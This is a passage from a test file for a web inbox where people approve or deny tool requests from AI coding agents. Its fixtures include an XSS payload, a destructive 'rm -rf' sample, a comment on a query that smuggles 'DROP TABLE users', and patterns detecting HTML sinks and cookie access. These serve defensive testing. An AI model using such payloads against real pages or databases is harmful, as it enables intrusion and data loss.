import { act, fireEvent, render, screen, within } from '@testing-library/preact';
import userEvent from '@testing-library/user-event';
import { afterEach, describe, expect, it, vi } from 'vitest';
import en from '../i18n/en.json';
import id from '../i18n/id.json';
import { setLang } from '../i18n';
import type { DecisionResult } from '../state/approval';
import { replayActive } from '../state/replay';
import { createStore, type Store } from '../state/store';
import type { CrewEvent } from '../state/types';
import { emulateReducedMotion, loadStyles, srcFile } from '../test/dom';
import { ApprovalInbox, ageMs, formatDuration } from './ApprovalInbox';

// approval-inbox capability (tasks 2.1-2.3, 3.1-3.4; FR-63..FR-66, FR-84, FR-85, NFR-09, SEC-09).
const T0 = Date.parse('2026-11-30T10:00:00.000Z');
const at = (s: number): string => new Date(T0 + s * 1000).toISOString();

let seq = 0;
const eid = (): string => `01JDK3W8Q2M7X4T9B6N5H${(++seq).toString(32).toUpperCase().padStart(5, '0')}`;

function request(rid: string, o: { tool?: string; command?: string; summary?: string; agent?: string; type?: string; change?: string; s?: number } = {}): CrewEvent {
  return {
    v: 0,
    id: eid(),
    ts: at(o.s ?? 0),
    harness: 'claude-code',
    session_id: 's1',
    agent: { id: o.agent ?? 'ag1', type: o.type ?? 'general-purpose' },
    change_id: o.change ?? 'add-x',
    kind: 'approval.request',
    payload: {
      request_id: rid,
      tool: o.tool ?? 'Bash',
      ...(o.command === undefined ? { command: 'ls -la' } : o.command === '' ? {} : { command: o.command }),
      ...(o.summary === undefined ? {} : { summary: o.summary }),
    },
  };
}

function decision(rid: string, outcome: string, by: string, s: number): CrewEvent {
  return { v: 0, id: eid(), ts: at(s), session_id: 's1', agent: { id: 'ag1' }, kind: 'approval.decision', payload: { request_id: rid, outcome, by } };
}

/** A store whose subscribers hear every change at once, so tests need no frame wait. */
const newStore = (): Store => createStore({ schedule: (cb) => cb() });
const feed = (store: Store, ...events: CrewEvent[]) => act(() => store.applyAll(events));

type Decide = (id: string, outcome: 'allow' | 'deny', message?: string) => Promise<DecisionResult>;
const ok = (): Decide => vi.fn(async () => ({ kind: 'ok' as const }));
const NOW = T0 + 12_000;

function setup(store: Store, decide: Decide = ok()) {
  const view = render(<ApprovalInbox store={store} decide={decide} now={NOW} />);
  return { ...view, decide };
}

const cards = () => screen.queryAllByTestId('approval-card');
type Table = Record<string, string>;
/** The texts of the cautions on the card, in order. */
const warnings = (card?: HTMLElement): string[] => (card === undefined ? screen : within(card)).queryAllByTestId('approval-warning').map((w) => w.textContent ?? '');
/** The caution with this message, from the given language table. */
const warningOf = (card: HTMLElement, key: string, table: Table = en): HTMLElement => {
  const w = within(card).queryAllByTestId('approval-warning').find((x) => x.textContent === table[key]);
  if (w === undefined) throw new Error(`no caution ${key}; have: ${warnings(card).join(' | ')}`);
  return w;
};
const describedBy = (el: Element): string[] => (el.getAttribute('aria-describedby') ?? '').split(' ').filter(Boolean);
const openDecided = async (user: ReturnType<typeof userEvent.setup>) => {
  const toggle = screen.getByTestId('decided-toggle');
  if (toggle.getAttribute('aria-expanded') !== 'true') await user.click(toggle);
};

afterEach(() => {
  vi.useRealTimers();
  replayActive.set(false);
});

describe('pending requests are listed with context', () => {
  it('FR-80: shows the empty state until a request arrives', () => {
    setup(newStore());
    expect(cards()).toHaveLength(0);
    expect(screen.getByText(en['inbox.empty'])).toBeTruthy();
  });

  it('FR-63: Request arrives: a card shows tool, command, agent, change, and age', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { tool: 'Bash', command: 'rm -rf build', agent: 'ag1', type: 'engineer', change: 'add-x' }));
    const [card] = cards();
    expect(card).toBeTruthy();
    expect(within(card!).getByRole('heading', { level: 4 }).textContent).toBe('Bash');
    expect(within(card!).getByTestId('approval-command').textContent).toBe('rm -rf build');
    expect(within(card!).getByTestId('approval-agent').textContent).toBe('engineer (ag1)');
    expect(within(card!).getByTestId('approval-change').textContent).toBe('add-x');
    expect(within(card!).getByTestId('approval-age').textContent).toBe('12 s');
    expect(screen.getByTestId('approval-pending-title').textContent).toBe(`${en['inbox.pending']} (1)`);
    // The empty state is gone while something is waiting.
    expect(screen.queryByText(en['inbox.empty'])).toBeNull();
  });

  it('FR-63: lists two pending requests oldest first', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('late', { tool: 'Write', s: 5 }), request('early', { tool: 'Bash', s: 1 }));
    expect(cards().map((c) => c.getAttribute('data-request-id'))).toEqual(['early', 'late']);
  });

  it('FR-63: shows an unassigned change and a note when the command was not captured', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { change: '', command: '' }));
    const [card] = cards();
    expect(within(card!).getByTestId('approval-change').textContent).toBe(en['inbox.unassigned']);
    expect(within(card!).getByText(en['inbox.nocommand'])).toBeTruthy();
  });

  it('FR-63: a request with no change_id shows its agent\'s change', async () => {
    const store = newStore();
    setup(store);
    // The Claude Code adapter does not stamp approval.request; the agent got its change from an earlier event.
    const work: CrewEvent = { v: 0, id: eid(), ts: at(0), session_id: 's1', agent: { id: 'ag1', type: 'engineer' }, change_id: 'add-agent-change', kind: 'tool.pre', payload: { tool: 'Read', call_id: 'c1' } };
    await feed(store, work, request('r1', { change: '' }));
    const [card] = cards();
    expect(within(card!).getByTestId('approval-change').textContent).toBe('add-agent-change');
  });

  it('FR-63: prefers the request\'s own change over its agent\'s', async () => {
    const store = newStore();
    setup(store);
    const work: CrewEvent = { v: 0, id: eid(), ts: at(0), session_id: 's1', agent: { id: 'ag1', type: 'engineer' }, change_id: 'add-agent-change', kind: 'tool.pre', payload: { tool: 'Read', call_id: 'c1' } };
    await feed(store, work, request('r1', { change: 'add-own' }));
    expect(within(cards()[0]!).getByTestId('approval-change').textContent).toBe('add-own');
  });

  it('FR-63, SEC-09: keeps the whole command in the page and toggles the visual clamp', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    const long = `echo ${'x'.repeat(400)}`;
    await feed(store, request('r1', { command: long }));
    const cmd = screen.getByTestId('approval-command');
    expect(cmd.textContent).toBe(long);
    expect(cmd.getAttribute('data-clamped')).toBe('true');
    // The toggle says how much it opens: the whole text (405 characters), not a count of what the clamp hides.
    const toggle = screen.getByRole('button', { name: `${en['inbox.show-all']}, 405 ${en['inbox.total.chars']}` });
    expect(toggle.getAttribute('aria-expanded')).toBe('false');
    await user.click(toggle);
    expect(cmd.getAttribute('data-clamped')).toBe('false');
    expect(screen.getByRole('button', { name: en['inbox.show-less'] }).getAttribute('aria-expanded')).toBe('true');
  });

  it('FR-63, SEC-07: a command over four lines says how many lines it holds', async () => {
    const store = newStore();
    setup(store);
    const lines = Array.from({ length: 13 }, (_, i) => `echo ${i}`).join('\n');
    await feed(store, request('r1', { command: lines }));
    expect(screen.getByRole('button', { name: `${en['inbox.show-all']}, 13 ${en['inbox.total.lines']}` })).toBeTruthy();
  });

  it('FR-63: a one-line command of astral characters is clamped by code points, not UTF-16 units', async () => {
    const store = newStore();
    setup(store);
    // 240 emoji are 480 UTF-16 units but 240 code points: at the limit, not over it, so no clamp and no toggle.
    await feed(store, request('r1', { command: '\u{1F600}'.repeat(240) }));
    expect(screen.getByTestId('approval-command').getAttribute('data-clamped')).toBe('false');
    expect(screen.queryByRole('button', { name: new RegExp(`^${en['inbox.show-all']}`) })).toBeNull();
  });

  it('FR-63: 241 astral characters are clamped and the toggle counts them as characters', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { command: '\u{1F600}'.repeat(241) }));
    expect(screen.getByTestId('approval-command').getAttribute('data-clamped')).toBe('true');
    expect(screen.getByRole('button', { name: `${en['inbox.show-all']}, 241 ${en['inbox.total.chars']}` })).toBeTruthy();
  });

  it('FR-63: shows no toggle for a short command', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1'));
    expect(screen.queryByRole('button', { name: en['inbox.show-all'] })).toBeNull();
  });
});

describe('age', () => {
  it('FR-63: clamps a negative age to zero and formats long waits', () => {
    const r = { requested_at: at(10) } as never;
    expect(ageMs(r, T0)).toBe(0);
    expect(ageMs({ requested_at: null } as never, T0)).toBe(0);
    expect(formatDuration(-5)).toBe('0 s');
    expect(formatDuration(59_999)).toBe('59 s');
    expect(formatDuration(185_000)).toBe('3 min 05 s');
    expect(formatDuration(3_725_000)).toBe('1 h 02 min');
  });

  it('FR-63, NFR-01: updates once a second from one shared ticker', async () => {
    vi.useFakeTimers({ toFake: ['setInterval', 'clearInterval', 'Date'], now: T0 + 5_000 });
    const store = newStore();
    render(<ApprovalInbox store={store} decide={ok()} />);
    await feed(store, request('a'), request('b'));
    expect(screen.getAllByTestId('approval-age').map((e) => e.textContent)).toEqual(['5 s', '5 s']);
    const spy = vi.spyOn(globalThis, 'setInterval');
    // FR-63: at least once per second, so one second later every age has moved on.
    await act(() => {
      vi.advanceTimersByTime(1000);
    });
    expect(screen.getAllByTestId('approval-age').map((e) => e.textContent)).toEqual(['6 s', '6 s']);
    await act(() => {
      vi.advanceTimersByTime(2000);
    });
    expect(screen.getAllByTestId('approval-age').map((e) => e.textContent)).toEqual(['8 s', '8 s']);
    expect(spy).not.toHaveBeenCalled(); // no second timer per card
  });
});

describe('approve and deny', () => {
  it('FR-64, SEC-07: Approve posts allow, disables both actions while in flight, and moves the card only on approval.decision', async () => {
    const user = userEvent.setup();
    const store = newStore();
    let release: (r: DecisionResult) => void = () => undefined;
    const decide = vi.fn(() => new Promise<DecisionResult>((res) => (release = res)));
    setup(store, decide);
    await feed(store, request('r1'));
    const approve = screen.getByRole('button', { name: /^Approve/ });
    const deny = screen.getByRole('button', { name: /^Deny/ });
    await user.click(approve);
    expect(decide).toHaveBeenCalledExactlyOnceWith('r1', 'allow', undefined);
    expect((approve as HTMLButtonElement).disabled).toBe(true);
    expect((deny as HTMLButtonElement).disabled).toBe(true);
    expect(screen.getByTestId('approval-status').textContent).toBe(en['inbox.sending']);
    await act(async () => release({ kind: 'ok' }));
    // The POST answered 200, but the card stays until the event arrives.
    expect(cards()).toHaveLength(1);
    expect(screen.getByTestId('approval-status').textContent).toBe(en['inbox.sent']);
    expect((screen.getByRole('button', { name: /^Approve/ }) as HTMLButtonElement).disabled).toBe(true);
    await feed(store, decision('r1', 'allow', 'user', 8));
    expect(cards()).toHaveLength(0);
    await openDecided(user);
    const item = screen.getByTestId('decided-item');
    expect(item.getAttribute('data-status')).toBe('approved');
    expect(item.textContent).toContain(en['status.approved']);
    expect(item.textContent).toContain(`${en['inbox.by']} ${en['inbox.by.user']}`);
    expect(item.textContent).toContain(`${en['inbox.took']} 8 s`);
  });

  it('FR-64: a second click while in flight sends nothing', async () => {
    const user = userEvent.setup();
    const store = newStore();
    const decide = vi.fn(() => new Promise<DecisionResult>(() => undefined));
    setup(store, decide);
    await feed(store, request('r1'));
    await user.click(screen.getByRole('button', { name: /^Approve/ }));
    await user.click(screen.getByRole('button', { name: /^Approve/ }));
    await user.click(screen.getByRole('button', { name: /^Deny/ }));
    expect(decide).toHaveBeenCalledTimes(1);
  });

  it('FR-65: Deny with reason: opens an inline field and posts deny with the message', async () => {
    const user = userEvent.setup();
    const store = newStore();
    const { decide } = setup(store);
    await feed(store, request('r1'));
    await user.click(screen.getByRole('button', { name: /^Deny/ }));
    const reason = screen.getByTestId('approval-reason') as HTMLTextAreaElement;
    expect(document.activeElement).toBe(reason); // focus stays in the card, no dialog
    expect(screen.queryByRole('dialog')).toBeNull();
    await user.type(reason, 'Use the scratch database instead.');
    await user.click(screen.getByTestId('approval-send-deny'));
    expect(decide).toHaveBeenCalledExactlyOnceWith('r1', 'deny', 'Use the scratch database instead.');
  });

  it('FR-65: Deny without a reason posts deny with no message text', async () => {
    const user = userEvent.setup();
    const store = newStore();
    const { decide } = setup(store);
    await feed(store, request('r1'));
    await user.click(screen.getByRole('button', { name: /^Deny/ }));
    await user.click(screen.getByTestId('approval-send-deny'));
    expect(decide).toHaveBeenCalledExactlyOnceWith('r1', 'deny', '');
  });

  it('FR-65: counts the reason in code points and stops at 2,000', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('r1'));
    await user.click(screen.getByRole('button', { name: /^Deny/ }));
    const reason = screen.getByTestId('approval-reason') as HTMLTextAreaElement;
    await act(() => {
      reason.value = '\u{1F600}'.repeat(2100);
      reason.dispatchEvent(new Event('input', { bubbles: true }));
    });
    expect(Array.from(reason.value)).toHaveLength(2000);
    expect(screen.getByText(new RegExp(`0 ${en['inbox.reason.left']}`))).toBeTruthy();
  });

  it('FR-65, FR-84: Escape cancels the reason field and returns focus to Deny', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('r1'));
    await user.click(screen.getByRole('button', { name: /^Deny/ }));
    await user.keyboard('{Escape}');
    expect(screen.queryByTestId('approval-reason')).toBeNull();
    await act(async () => undefined);
    expect(document.activeElement).toBe(screen.getByRole('button', { name: /^Deny/ }));
  });

  it('FR-64: Conflict from another tab: 409 shows the notice and moves the card to the decided list', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store, vi.fn(async () => ({ kind: 'conflict' as const })));
    await feed(store, request('r1'));
    await user.click(screen.getByRole('button', { name: /^Approve/ }));
    expect(cards()).toHaveLength(0);
    const item = screen.getByTestId('decided-item');
    expect(screen.getByTestId('decided-toggle').getAttribute('aria-expanded')).toBe('true');
    expect(item.getAttribute('data-status')).toBe('resolved');
    expect(item.textContent).toContain(en['status.resolved']);
    expect(item.textContent).toContain(en['inbox.conflict']);
    expect(screen.getByTestId('approval-announcer').textContent).toBe(en['inbox.conflict']);
    // The other tab's decision then arrives and the item shows the real outcome.
    await feed(store, decision('r1', 'deny', 'user', 4));
    expect(screen.getByTestId('decided-item').getAttribute('data-status')).toBe('denied');
    expect(screen.getByTestId('decided-item').textContent).not.toContain(en['inbox.conflict']);
  });

  it('FR-64: 404 says the server no longer holds the request', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store, vi.fn(async () => ({ kind: 'gone' as const })));
    await feed(store, request('r1'));
    await user.click(screen.getByRole('button', { name: /^Approve/ }));
    const item = screen.getByTestId('decided-item');
    expect(item.getAttribute('data-status')).toBe('gone');
    expect(item.textContent).toContain(en['inbox.gone']);
  });

  it.each([
    ['error', 'inbox.error.network'],
    ['unauthorized', 'inbox.error.unauthorized'],
  ] as const)('FR-64: a %s answer keeps the card and re-enables both actions', async (kind, key) => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store, vi.fn(async () => ({ kind }) as DecisionResult));
    await feed(store, request('r1'));
    await user.click(screen.getByRole('button', { name: /^Approve/ }));
    expect(cards()).toHaveLength(1);
    expect(screen.getByTestId('approval-status').textContent).toBe(en[key]);
    expect((screen.getByRole('button', { name: /^Approve/ }) as HTMLButtonElement).disabled).toBe(false);
    expect((screen.getByRole('button', { name: /^Deny/ }) as HTMLButtonElement).disabled).toBe(false);
  });

  it('SEC-07: has no bulk approve or deny control', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('a'), request('b'), request('c'));
    const names = screen.getAllByRole('button').map((b) => b.getAttribute('aria-label') ?? b.textContent ?? '');
    expect(names.filter((n) => n.startsWith(en['inbox.approve']))).toHaveLength(3);
    expect(names.some((n) => /\ball\b/i.test(n.replace(en['inbox.show-all'], '')))).toBe(false);
  });

  it('SEC-07: never decides by itself: nothing is posted until a button is activated', async () => {
    const store = newStore();
    const { decide } = setup(store);
    await feed(store, request('a'), request('b'));
    await act(async () => undefined);
    expect(decide).not.toHaveBeenCalled();
  });
});

describe('decided requests collapse', () => {
  it('FR-66: Expired request: leaves the pending region and is listed as "Expired, sent to terminal"', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('r1'), request('r2', { s: 1 }));
    await feed(store, decision('r1', 'expired', 'timeout', 120));
    expect(cards().map((c) => c.getAttribute('data-request-id'))).toEqual(['r2']);
    // Collapsed by default.
    expect(screen.getByTestId('decided-toggle').getAttribute('aria-expanded')).toBe('false');
    expect(screen.getByTestId('decided-item').closest('[hidden]')).not.toBeNull();
    await openDecided(user);
    const item = screen.getByTestId('decided-item');
    expect(item.textContent).toContain('Expired, sent to terminal');
    expect(item.textContent).toContain(`${en['inbox.by']} ${en['inbox.by.timeout']}`);
    expect(item.textContent).toContain(`${en['inbox.took']} 2 min 00 s`);
  });

  it.each([
    ['allow', 'approved', 'user'],
    ['deny', 'denied', 'user'],
    ['expired', 'expired', 'timeout'],
    ['released', 'released', 'viewer_left'],
    ['Allow please', 'closed', 'user'],
  ] as const)('FR-66, SEC-07: shows outcome %s as %s, never interpreting free text', async (outcome, kind, by) => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('r1'), decision('r1', outcome, by, 3));
    await openDecided(user);
    const item = screen.getByTestId('decided-item');
    expect(item.getAttribute('data-status')).toBe(kind);
    if (kind === 'closed') expect(item.textContent).toContain(outcome); // shown as the text it is
  });

  it('FR-66: shows the empty state and the decided list together when nothing is waiting', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1'), decision('r1', 'allow', 'user', 1));
    expect(screen.getByText(en['inbox.empty'])).toBeTruthy();
    expect(screen.getByTestId('decided-toggle').textContent).toContain(`${en['inbox.decided']} (1)`);
  });

  it('FR-66: lists the newest decision first', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('a'), request('b'), decision('b', 'allow', 'user', 5), decision('a', 'deny', 'user', 9));
    await openDecided(user);
    expect(screen.getAllByTestId('decided-item').map((i) => i.getAttribute('data-request-id'))).toEqual(['a', 'b']);
  });
});

describe('agent text is rendered as text', () => {
  const HOSTILE = '<img src=x onerror=alert(1)>';

  it('SEC-09: Markup in a command: the card shows the literal characters and creates no element', async () => {
    const store = newStore();
    const { container } = setup(store);
    await feed(store, request('r1', { command: HOSTILE, tool: '<b>Bash</b>', agent: '<i>ag</i>', type: '', change: '<u>c</u>' }));
    expect(screen.getByTestId('approval-command').textContent).toBe(HOSTILE);
    expect(screen.getByTestId('approval-command').children).toHaveLength(0);
    expect(container.querySelectorAll('img, b, i, u, script')).toHaveLength(0);
    expect(screen.getByTestId('approval-agent').textContent).toBe('<i>ag</i>');
    expect(screen.getByTestId('approval-change').textContent).toBe('<u>c</u>');
  });

  it('SEC-09: also in the decided list', async () => {
    const user = userEvent.setup();
    const store = newStore();
    const { container } = setup(store);
    await feed(store, request('r1', { command: HOSTILE, tool: '<b>x</b>' }), decision('r1', '<script>1</script>', '<i>by</i>', 2));
    await openDecided(user);
    expect(container.querySelectorAll('img, b, i, script')).toHaveLength(0);
    expect(screen.getByTestId('decided-item').textContent).toContain(HOSTILE);
  });

  it('SEC-09, SEC-08: the sources have no HTML-string sinks and no literal user-visible text', () => {
    for (const file of ['components/ApprovalInbox.tsx', 'components/AgentText.tsx', 'components/StatusBadge.tsx', 'state/approval.ts', 'state/ticker.ts']) {
      const src = srcFile(file);
      expect(src, file).not.toMatch(/innerHTML|outerHTML|dangerouslySetInnerHTML|insertAdjacentHTML|document\.write|\beval\(|new Function/);
      expect(src, file).not.toMatch(/localStorage|sessionStorage|document\.cookie/);
    }
    // No literal text between tags: every child is an expression.
    for (const file of ['components/ApprovalInbox.tsx', 'components/AgentText.tsx', 'components/StatusBadge.tsx']) {
      expect(srcFile(file), file).not.toMatch(/(<[A-Za-z][^<>]*[^=-]>|<\/[A-Za-z]+>)\s*[A-Za-z][^<>{}]*</);
    }
  });
});

describe('keyboard and focus', () => {
  it('FR-84, NFR-09: Keyboard-only decision: Tab to Deny, Enter, type, submit; focus moves to the next pending card', async () => {
    const user = userEvent.setup();
    const store = newStore();
    const { decide } = setup(store);
    await feed(store, request('r1', { s: 0 }), request('r2', { s: 1 }));
    // Skip the empty-state-free region: the first tab stops are the first card's buttons.
    await user.tab();
    expect(document.activeElement?.textContent).toBe(en['inbox.approve']);
    await user.tab();
    expect(document.activeElement?.textContent).toBe(en['inbox.deny']);
    await user.keyboard('{Enter}');
    expect(document.activeElement).toBe(screen.getByTestId('approval-reason'));
    await user.keyboard('Not now.');
    await user.tab(); // Send denial
    expect(document.activeElement).toBe(screen.getByTestId('approval-send-deny'));
    await user.keyboard('{Enter}');
    expect(decide).toHaveBeenCalledExactlyOnceWith('r1', 'deny', 'Not now.');
    await feed(store, decision('r1', 'deny', 'user', 4));
    const next = cards()[0]!;
    expect(next.getAttribute('data-request-id')).toBe('r2');
    expect(document.activeElement).toBe(next.querySelector('article'));
    // Tab then reaches the next card's Approve.
    await user.tab();
    expect(document.activeElement?.textContent).toBe(en['inbox.approve']);
  });

  it('FR-84: with no pending card left, focus moves to the inbox heading', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('r1'));
    await user.tab();
    await user.keyboard('{Enter}'); // Approve
    await feed(store, decision('r1', 'allow', 'user', 2));
    expect(document.activeElement?.id).toBe('inbox-title');
  });

  it('FR-84: does not take focus when the user is working elsewhere', async () => {
    const user = userEvent.setup();
    const store = newStore();
    render(
      <>
        <ApprovalInbox store={store} decide={ok()} now={NOW} />
        <button type="button">elsewhere</button>
      </>,
    );
    await feed(store, request('r1'));
    await user.tab();
    await user.tab();
    await user.tab(); // Approve, Deny, then the other button
    expect(document.activeElement?.textContent).toBe('elsewhere');
    await feed(store, decision('r1', 'allow', 'user', 2));
    expect(document.activeElement?.textContent).toBe('elsewhere');
  });

  it('FR-84: gives each action a name that starts with its visible text and says which request it acts on', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { tool: 'Bash', agent: 'ag1', type: '' }));
    expect(screen.getByRole('button', { name: `${en['inbox.approve']}: Bash, ag1` })).toBeTruthy();
    expect(screen.getByRole('button', { name: `${en['inbox.deny']}: Bash, ag1` })).toBeTruthy();
  });

  it('FR-84, NFR-09: shows the focus ring from the global rule and names the card region', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1'));
    expect(srcFile('styles/global.css')).toMatch(/:focus-visible\s*\{\s*outline:\s*2px solid var\(--focus\);/);
    expect(screen.getByRole('article', { name: 'Bash' })).toBeTruthy();
  });
});

describe('status as word and icon', () => {
  it('FR-85: Status as word and icon: pending, approved, denied, and expired each show a word and an icon', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(
      store,
      request('p', { s: 9 }),
      request('a'),
      request('d'),
      request('e'),
      decision('a', 'allow', 'user', 1),
      decision('d', 'deny', 'user', 2),
      decision('e', 'expired', 'timeout', 3),
    );
    await openDecided(user);
    const badges = screen.getAllByTestId('status-badge');
    const words = badges.map((b) => b.querySelector('.sw-status__word')!.textContent);
    expect(words.sort()).toEqual([en['status.approved'], en['status.denied'], en['status.requestExpired'], en['status.pending']].sort());
    for (const b of badges) expect(b.querySelector('svg[aria-hidden="true"]')).toBeTruthy();
  });

  it('FR-85: stays readable with colour removed: the badge text carries the status', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('p'));
    const badge = screen.getByTestId('status-badge');
    // Colour is only a reinforcement: the badge's text alone names the state.
    expect(badge.textContent).toBe(en['status.pending']);
  });
});

describe('reduced motion and live announcements', () => {
  it('NFR-09, FR-84: Request arrives with reduced motion: no transition, and the live region names the tool and the agent', async () => {
    emulateReducedMotion('reduce');
    loadStyles();
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { tool: 'Bash', agent: 'ag1', type: '' }));
    const li = cards()[0]!;
    expect(getComputedStyle(li).animationDuration).toMatch(/^0s(, 0s)*$/);
    const region = screen.getByTestId('approval-announcer');
    expect(region.getAttribute('aria-live')).toBe('polite');
    expect(region.getAttribute('role')).toBe('status');
    expect(region.textContent).toBe(`${en['inbox.announce']}: Bash, ag1. ${en['inbox.args']}`);
  });

  it('NFR-09: animates the card when motion is allowed (control case)', async () => {
    loadStyles();
    const store = newStore();
    setup(store);
    await feed(store, request('r1'));
    expect(getComputedStyle(cards()[0]!).animationDuration).toBe('180ms');
  });

  it('FR-84, NFR-09: announces each new request once, not again on later updates', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { agent: 'a1', type: '' }));
    const region = screen.getByTestId('approval-announcer');
    expect(region.textContent).toContain('a1');
    await feed(store, request('r2', { agent: 'a2', type: '', s: 1 }));
    expect(region.textContent).toBe(`${en['inbox.announce']}: Bash, a2. ${en['inbox.args']}`);
    await feed(store, decision('r1', 'allow', 'user', 3));
    expect(region.textContent).toBe(`${en['inbox.announce']}: Bash, a2. ${en['inbox.args']}`);
  });
});

describe('i18n', () => {
  it('FR-82: Both locales render: every inbox string comes from the message tables', async () => {
    const user = userEvent.setup();
    for (const [lang, table] of [['en', en], ['id', id]] as const) {
      const store = newStore();
      setLang(lang);
      const { unmount } = setup(store);
      await feed(store, request(`r-${lang}`, { s: lang === 'en' ? 0 : 1 }));
      expect(screen.getByRole('button', { name: new RegExp(`^${table['inbox.approve']}`) })).toBeTruthy();
      expect(screen.getByRole('button', { name: new RegExp(`^${table['inbox.deny']}`) })).toBeTruthy();
      expect(screen.getByTestId('approval-pending-title').textContent).toContain(table['inbox.pending']);
      await feed(store, decision(`r-${lang}`, 'expired', 'timeout', 90));
      await openDecided(user);
      expect(screen.getByTestId('decided-item').textContent).toContain(table['status.requestExpired']);
      expect(screen.getByTestId('decided-item').textContent).toContain(table['inbox.by.timeout']);
      unmount();
    }
    expect(id['status.requestExpired']).not.toBe(en['status.requestExpired']);
  });
});

// ------------------------------------------------- round 1 of stage 5 (review fixes)

describe('FR-63: a tool with no command shows its arguments', () => {
  it('S1: a Write request shows its summary and no false "capture is off" note', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('w1', { tool: 'Write', command: '', summary: 'Write /workspace/project/config/prod.env' }));
    const [card] = cards();
    const shown = within(card!).getByTestId('approval-command');
    expect(shown.textContent).toBe('Write /workspace/project/config/prod.env');
    expect(shown.getAttribute('data-source')).toBe('summary');
    expect(within(card!).getByText(en['inbox.summary'])).toBeTruthy();
    expect(within(card!).queryByText(en['inbox.nocommand'])).toBeNull();
  });

  it('S1: a WebFetch request shows its address', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('f1', { tool: 'WebFetch', command: '', summary: 'WebFetch https://example.invalid/upload' }));
    expect(screen.getByTestId('approval-command').textContent).toBe('WebFetch https://example.invalid/upload');
  });

  it('S1: a summary equal to the tool name adds nothing, so the neutral note shows', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('w1', { tool: 'Write', command: '', summary: 'Write' }));
    const [card] = cards();
    expect(within(card!).queryByTestId('approval-command')).toBeNull();
    expect(within(card!).getByText(en['inbox.nocommand'])).toBeTruthy();
  });

  it('S1: the note makes no claim about content capture, in either language', () => {
    for (const table of [en, id]) expect(table['inbox.nocommand']).not.toMatch(/capture|penyimpanan isi/i);
  });

  it('S1: a command wins over a summary', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('b1', { command: 'make test', summary: 'Bash: make test' }));
    const shown = screen.getByTestId('approval-command');
    expect(shown.textContent).toBe('make test');
    expect(shown.getAttribute('data-source')).toBe('command');
  });

  it('S1: the decided list shows the summary of a request with no command', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('w1', { tool: 'Write', command: '', summary: 'Write /a/b.env' }), decision('w1', 'deny', 'user', 3));
    await openDecided(user);
    expect(screen.getByTestId('decided-item').textContent).toContain('Write /a/b.env');
  });
});

describe('FR-63, SEC-07: a summary is only part of the call', () => {
  // The adapter keeps the first non-empty line of one argument and cuts it at 200 code points (normalize.go summary, oneLine).
  const path200 = `${'/workspace/'.padEnd(200, 'a')}`;

  async function expectPartial(summary: string, tool = 'Write'): Promise<void> {
    const [card] = cards();
    const shown = within(card!).getByTestId('approval-command');
    expect(shown.textContent).toBe(summary);
    expect(shown.getAttribute('data-source')).toBe('summary');
    // The caption names it a summary, not "Details".
    expect(within(card!).getByText(en['inbox.summary'])).toBeTruthy();
    expect(en['inbox.summary']).not.toBe('Details');
    const warn = within(card!).getByTestId('approval-warning');
    expect(warn.textContent).toBe(en['inbox.partial']);
    expect(warn.querySelector('svg')).not.toBeNull(); // an icon as well as the words
    const article = card!.querySelector('article')!;
    expect(article.getAttribute('aria-describedby')).toBe(warn.id);
    expect(within(card!).getByRole('button', { name: new RegExp(`^Approve: ${tool}`) }).getAttribute('aria-describedby')).toBe(warn.id);
    expect(screen.getByTestId('approval-announcer').textContent).toContain(en['inbox.partial']);
  }

  it('a bare 200-code-point path (the adapter cut) carries the notice, though it is far below 2,000', async () => {
    const store = newStore();
    setup(store);
    expect(Array.from(path200)).toHaveLength(200);
    await feed(store, request('w1', { tool: 'Write', command: '', summary: path200 }));
    await expectPartial(path200);
  });

  it('the first line of a two-line query is shown with the notice, not as the whole call', async () => {
    const store = newStore();
    setup(store);
    // {"query":"SELECT 1;\nDROP TABLE users;"} reaches the card as its first line only.
    await feed(store, request('q1', { tool: 'mcp__db__query', command: '', summary: 'SELECT 1;' }));
    await expectPartial('SELECT 1;', 'mcp__db__query');
  });

  it('an input with only a description shows that line with the notice', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('m1', { tool: 'mcp__db__query', command: '', summary: 'List users' }));
    await expectPartial('List users', 'mcp__db__query');
  });

  it('a short summary has the notice too, in Bahasa Indonesia', async () => {
    setLang('id');
    const store = newStore();
    setup(store);
    await feed(store, request('w1', { tool: 'Write', command: '', summary: '/a/b.env' }));
    expect(screen.getByTestId('approval-warning').textContent).toBe(id['inbox.partial']);
    expect(screen.getByText(id['inbox.summary'])).toBeTruthy();
    setLang('en');
  });

  it('a command is whole: no partial notice, but the card says only the command is shown', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('b1', { command: 'make test', summary: 'make test' }));
    expect(warnings()).toEqual([en['inbox.args']]);
  });

  it('with no command and no summary beyond the tool name there is nothing to call partial', async () => {
    const store = newStore();
    setup(store);
